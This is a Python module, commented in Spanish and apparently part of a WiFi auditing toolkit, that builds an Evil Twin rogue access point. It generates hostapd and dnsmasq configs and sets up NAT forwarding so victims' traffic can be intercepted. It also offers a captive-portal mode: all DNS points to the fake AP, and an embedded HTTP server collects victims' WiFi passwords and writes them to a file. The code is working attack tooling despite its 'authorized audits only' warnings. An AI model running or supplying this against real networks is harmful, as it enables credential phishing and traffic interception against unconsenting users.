#!/usr/bin/env python3
"""Evil Twin / Rogue AP con hostapd + dnsmasq.

Levanta un punto de acceso gemelo (abierto) del objetivo. Dos modos:
  - NAT: da internet real a las victimas a traves de otra interfaz (analisis
    de trafico).
  - Portal cautivo: sirve una plantilla HTML (de plugins/portals/) que solicita
    la clave WiFi y la registra.

Antes de levantar el AP ejecuta comprobaciones (pre-flight): modo AP soportado
por la interfaz y procesos que puedan secuestrarla (NetworkManager/wpa_supplicant).
El teardown elimina solo las reglas iptables que anade, sin tocar el resto del
firewall. Requiere DOS interfaces WiFi (una en modo AP, la del monitor para
deauth) o una compatible con AP. Uso exclusivo en auditorias autorizadas.
"""

import os
import time
import signal
from pathlib import Path

from utilitis.activeDisable import loadMonitorIface
from utilitis.terminal import launchInTerminal
from utilitis.common import (
    RED, GREEN, YELLOW, GRAY, RESET,
    capturesPath, requireTools, runCommand, shQuote,
)
from config.logEvent import logEvent

AP_IP = "10.0.0.1"
AP_CIDR = "10.0.0.1/24"
DHCP_RANGE = "10.0.0.10,10.0.0.250,255.255.255.0,12h"

# Procesos que suelen reclamar la interfaz y romper hostapd.
CONFLICTING_PROCS = ("NetworkManager", "wpa_supplicant")


def _wifiIfaces():
    """Lista las interfaces wifi conocidas por 'iw dev'."""
    res = runCommand(["iw", "dev"], timeout=10)
    if res is None:
        return []
    return [ln.split()[1] for ln in res.stdout.splitlines()
            if ln.strip().startswith("Interface")]


def _pickApIface():
    ifaces = _wifiIfaces()
    if not ifaces:
        print(f"{RED}[!] No se detectaron interfaces wifi.{RESET}")
        return None
    print(f"\n{GRAY}Interfaces disponibles para el AP falso:{RESET}")
    for i, name in enumerate(ifaces):
        print(f"  {i}. {name}")
    sel = input("Interfaz para el AP: ").strip()
    if not sel.isdigit() or int(sel) >= len(ifaces):
        print(f"{RED}[!] Seleccion invalida.{RESET}")
        return None
    return ifaces[int(sel)]


def _apModeSupported(iface):
    """Comprueba si la interfaz declara soporte de modo AP via 'iw'.

    Resuelve el phy de la interfaz y busca 'AP' en sus modos soportados.

    Args:
        iface: Nombre de la interfaz (p.ej. wlan0).

    Returns:
        bool | None: True/False si se pudo determinar; None si no.
    """
    res = runCommand(["iw", "dev", iface, "info"], timeout=10)
    if res is None:
        return None
    info = res.stdout

    phy = None
    for ln in info.splitlines():
        ln = ln.strip()
        if ln.startswith("wiphy"):
            phy = ln.split()[1]
            break
    if phy is None:
        return None

    res = runCommand(["iw", "phy", f"phy{phy}", "info"], timeout=10)
    if res is None:
        return None
    phyInfo = res.stdout

    # La seccion "Supported interface modes" lista cada modo con "* <modo>".
    inModes = False
    for ln in phyInfo.splitlines():
        stripped = ln.strip()
        if "Supported interface modes" in stripped:
            inModes = True
            continue
        if inModes:
            if stripped.startswith("*"):
                if stripped.lstrip("* ").strip() == "AP":
                    return True
            elif stripped and not stripped.startswith("*"):
                break
    return False


def _warnConflicts():
    """Avisa (sin matar) de procesos que pueden secuestrar la interfaz."""
    found = []
    for name in CONFLICTING_PROCS:
        res = runCommand(["pgrep", "-x", name], timeout=5, quiet=True)
        if res is not None and res.returncode == 0:
            found.append(name)
    if found:
        print(f"{YELLOW}[!] En ejecucion: {', '.join(found)}. Pueden reclamar la interfaz y tumbar hostapd.{RESET}")
        print(f"{GRAY}    Si el AP no levanta, deten estos servicios o usa 'airmon-ng check kill'.{RESET}")
    return found


def _preflight(apIface, monIface):
    """Comprobaciones previas al AP. Devuelve True si se debe continuar."""
    if apIface == monIface:
        print(f"{YELLOW}[!] Usaras la misma interfaz del monitor; no podras deauth en paralelo.{RESET}")

    apOk = _apModeSupported(apIface)
    if apOk is False:
        print(f"{RED}[!] {apIface} no declara soporte de modo AP. hostapd fallara casi seguro.{RESET}")
        ans = input("¿Continuar de todas formas? (s/n): ").strip().lower()
        if ans not in ("s", "y"):
            return False
    elif apOk is None:
        print(f"{GRAY}[*] No se pudo verificar el soporte de modo AP de {apIface} (se continua).{RESET}")
    else:
        print(f"{GREEN}[+] {apIface} soporta modo AP.{RESET}")

    _warnConflicts()
    return True


def _portalsDir():
    """Carpeta de plantillas de portal (plugins/portals)."""
    return Path(__file__).resolve().parent.parent / "plugins" / "portals"


def _listPortalTemplates():
    """Lista las plantillas .html disponibles, creando la carpeta si falta."""
    pdir = _portalsDir()
    pdir.mkdir(parents=True, exist_ok=True)
    return sorted(pdir.glob("*.html"))


def _pickPortalTemplate():
    """Permite elegir una plantilla de portal; None si no hay o se cancela."""
    templates = _listPortalTemplates()
    if not templates:
        print(f"{RED}[!] No hay plantillas en {_portalsDir()}.{RESET}")
        print(f"{GRAY}    Anade un .html (ver README) o reinstala generic.html.{RESET}")
        return None
    print(f"\n{GRAY}Plantillas de portal disponibles:{RESET}")
    for i, t in enumerate(templates, 1):
        print(f"  {i}. {t.name}")
    sel = input("Elige plantilla [1]: ").strip() or "1"
    if not sel.isdigit() or not (1 <= int(sel) <= len(templates)):
        print(f"{RED}[!] Seleccion invalida.{RESET}")
        return None
    return templates[int(sel) - 1]


def _writeConfigs(workDir, apIface, essid, channel, captive):
    hostapdConf = workDir / "hostapd.conf"
    hostapdConf.write_text(
        f"interface={apIface}\n"
        "driver=nl80211\n"
        f"ssid={essid}\n"
        "hw_mode=g\n"
        f"channel={channel}\n"
        "macaddr_acl=0\n"
        "ignore_broadcast_ssid=0\n"
    )

    dnsmasqConf = workDir / "dnsmasq.conf"
    lines = [
        f"interface={apIface}",
        f"dhcp-range={DHCP_RANGE}",
        f"dhcp-option=3,{AP_IP}",
        f"dhcp-option=6,{AP_IP}",
    ]
    if captive:
        # Resuelve cualquier dominio hacia el portal.
        lines.append(f"address=/#/{AP_IP}")
    else:
        lines.append("server=8.8.8.8")
    dnsmasqConf.write_text("\n".join(lines) + "\n")

    return hostapdConf, dnsmasqConf


def _setupNetwork(apIface, inetIface, captive):
    runCommand(["ip", "link", "set", apIface, "down"], timeout=10)
    runCommand(["iw", "dev", apIface, "set", "type", "managed"], timeout=10)
    runCommand(["ip", "link", "set", apIface, "up"], timeout=10)
    runCommand(["ip", "addr", "flush", "dev", apIface], timeout=10)
    runCommand(["ip", "addr", "add", AP_CIDR, "dev", apIface], timeout=10)
    runCommand(["sysctl", "-w", "net.ipv4.ip_forward=1"], timeout=10)

    if not captive and inetIface:
        runCommand(
            ["iptables", "-t", "nat", "-A", "POSTROUTING", "-o", inetIface, "-j", "MASQUERADE"],
            timeout=10)
        runCommand(
            ["iptables", "-A", "FORWARD", "-i", apIface, "-o", inetIface, "-j", "ACCEPT"],
            timeout=10)
        runCommand(
            ["iptables", "-A", "FORWARD", "-i", inetIface, "-o", apIface,
             "-m", "state", "--state", "RELATED,ESTABLISHED", "-j", "ACCEPT"],
            timeout=10)


def _teardown(apIface, inetIface=None, captive=True):
    # Borramos SOLO las reglas que anadimos (no 'iptables --flush', que
    # destruiria el firewall del usuario). El modo cautivo no anade reglas NAT.
    if not captive and inetIface:
        runCommand(
            ["iptables", "-t", "nat", "-D", "POSTROUTING", "-o", inetIface, "-j", "MASQUERADE"],
            timeout=10, quiet=True)
        runCommand(
            ["iptables", "-D", "FORWARD", "-i", apIface, "-o", inetIface, "-j", "ACCEPT"],
            timeout=10, quiet=True)
        runCommand(
            ["iptables", "-D", "FORWARD", "-i", inetIface, "-o", apIface,
             "-m", "state", "--state", "RELATED,ESTABLISHED", "-j", "ACCEPT"],
            timeout=10, quiet=True)
    runCommand(["sysctl", "-w", "net.ipv4.ip_forward=0"], timeout=10, quiet=True)
    runCommand(["ip", "addr", "flush", "dev", apIface], timeout=10, quiet=True)


def evilTwin(target):
    """Orquesta el AP gemelo. Requiere hostapd y dnsmasq."""
    if not requireTools("hostapd", "dnsmasq"):
        return
    if not target:
        print(f"{RED}[!] Selecciona primero una red objetivo (Opción 4).{RESET}")
        return

    print(f"\n{YELLOW}[!] Evil Twin: solo en auditorias autorizadas.{RESET}")
    apIface = _pickApIface()
    if not apIface:
        return

    monIface = loadMonitorIface()
    if not _preflight(apIface, monIface):
        return

    essid = input(f"ESSID del AP falso [{target['essid']}]: ").strip() or target["essid"]
    channel = input(f"Canal [{target['ch']}]: ").strip() or target["ch"]

    print("\nModo:")
    print("1. Portal cautivo (solicita la clave WiFi)")
    print("2. NAT con salida a internet (otra interfaz)")
    mode = input("Elige el modo [1]: ").strip() or "1"
    captive = mode != "2"

    inetIface = None
    if not captive:
        inetIface = input("Interfaz con internet (p.ej. eth0): ").strip()
        if not inetIface:
            print(f"{RED}[!] Se necesita una interfaz de internet para el modo NAT.{RESET}")
            return

    template = None
    if captive:
        template = _pickPortalTemplate()
        if not template:
            return

    workDir = capturesPath() / "eviltwin"
    workDir.mkdir(parents=True, exist_ok=True)
    hostapdConf, dnsmasqConf = _writeConfigs(workDir, apIface, essid, channel, captive)

    print(f"{GRAY}[*] Configurando red en {apIface} ({AP_IP})...{RESET}")
    _setupNetwork(apIface, inetIface, captive)

    # DHCP/DNS
    runCommand(["pkill", "-f", "dnsmasq"], timeout=10, quiet=True)
    launchInTerminal("Evil Twin: dnsmasq",
                     f"dnsmasq -C {shQuote(str(dnsmasqConf))} -d", keepOpen=True)
    time.sleep(1)

    portalProc = None
    if captive:
        credsFile = workDir / "credenciales.txt"
        portalScript = _writePortal(workDir, essid, credsFile, template)
        portalProc = launchInTerminal(
            "Evil Twin: portal cautivo",
            f"python3 {shQuote(str(portalScript))}", keepOpen=True)
        print(f"{GREEN}[+] Portal '{template.name}' activo. Credenciales -> {credsFile}{RESET}")

    # AP
    print(f"{GREEN}[+] Levantando AP '{essid}' en canal {channel}...{RESET}")
    launchInTerminal("Evil Twin: hostapd",
                     f"hostapd {shQuote(str(hostapdConf))}", keepOpen=True)
    logEvent(f"Evil Twin levantado: ssid={essid} iface={apIface} captive={captive}")

    print(f"\n{GRAY}[*] AP en marcha. Deten y limpia cuando termines.{RESET}")
    input("Pulsa ENTER para DETENER el Evil Twin y restaurar la red...")

    runCommand(["pkill", "hostapd"], timeout=10, quiet=True)
    runCommand(["pkill", "-f", "dnsmasq"], timeout=10, quiet=True)
    if portalProc:
        try:
            os.killpg(os.getpgid(portalProc.pid), signal.SIGTERM)
        except Exception:
            portalProc.terminate()
    _teardown(apIface, inetIface, captive)
    print(f"{GREEN}[+] Evil Twin detenido y red restaurada.{RESET}")
    input("\nENTER para volver al menu...")


def _writePortal(workDir, essid, credsFile, templateFile):
    """Escribe el servidor del portal (sirve la plantilla elegida) y lo devuelve.

    Args:
        workDir: Carpeta de trabajo del Evil Twin.
        essid: ESSID que se sustituye en la plantilla (marcador __ESSID__).
        credsFile: Fichero donde el servidor registra lo recibido.
        templateFile: Ruta del .html de plugins/portals a servir.

    Returns:
        Path del script de servidor generado.
    """
    script = workDir / "portal_server.py"
    content = (
        PORTAL_TEMPLATE
        .replace("__ESSID__", essid.replace('"', "").replace("'", ""))
        .replace("__CREDS__", str(credsFile).replace("\\", "/"))
        .replace("__TEMPLATE__", str(templateFile).replace("\\", "/"))
    )
    script.write_text(content)
    return script


# Servidor de portal cautivo generico. Carga la plantilla HTML elegida (ruta en
# __TEMPLATE__), sustituye __ESSID__ y registra lo enviado. Uso solo en pruebas
# autorizadas. Los marcadores se sustituyen al escribir el archivo.
PORTAL_TEMPLATE = r'''#!/usr/bin/env python3
import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs

ESSID = "__ESSID__"
CREDS = "__CREDS__"
TEMPLATE = "__TEMPLATE__"

try:
    with open(TEMPLATE, "r", encoding="utf-8") as f:
        PAGE = f.read().replace("__ESSID__", ESSID)
except Exception:
    PAGE = "<p>Red: %s</p>" % ESSID

class H(BaseHTTPRequestHandler):
    def _send(self, body):
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(body.encode())
    def do_GET(self):
        self._send(PAGE)
    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        data = parse_qs(self.rfile.read(length).decode(errors="ignore"))
        pwd = data.get("password", [""])[0]
        with open(CREDS, "a", encoding="utf-8") as f:
            f.write("%s | %s | %s\n" % (datetime.datetime.now().isoformat(), ESSID, pwd))
        print("[+] Credencial recibida:", pwd)
        self._send("<p>Conectando... puede tardar unos segundos.</p>")
    def log_message(self, *a):
        pass

if __name__ == "__main__":
    print("[*] Portal cautivo en http://10.0.0.1:80  (ESSID:", ESSID, ")")
    HTTPServer(("0.0.0.0", 80), H).serve_forever()
'''
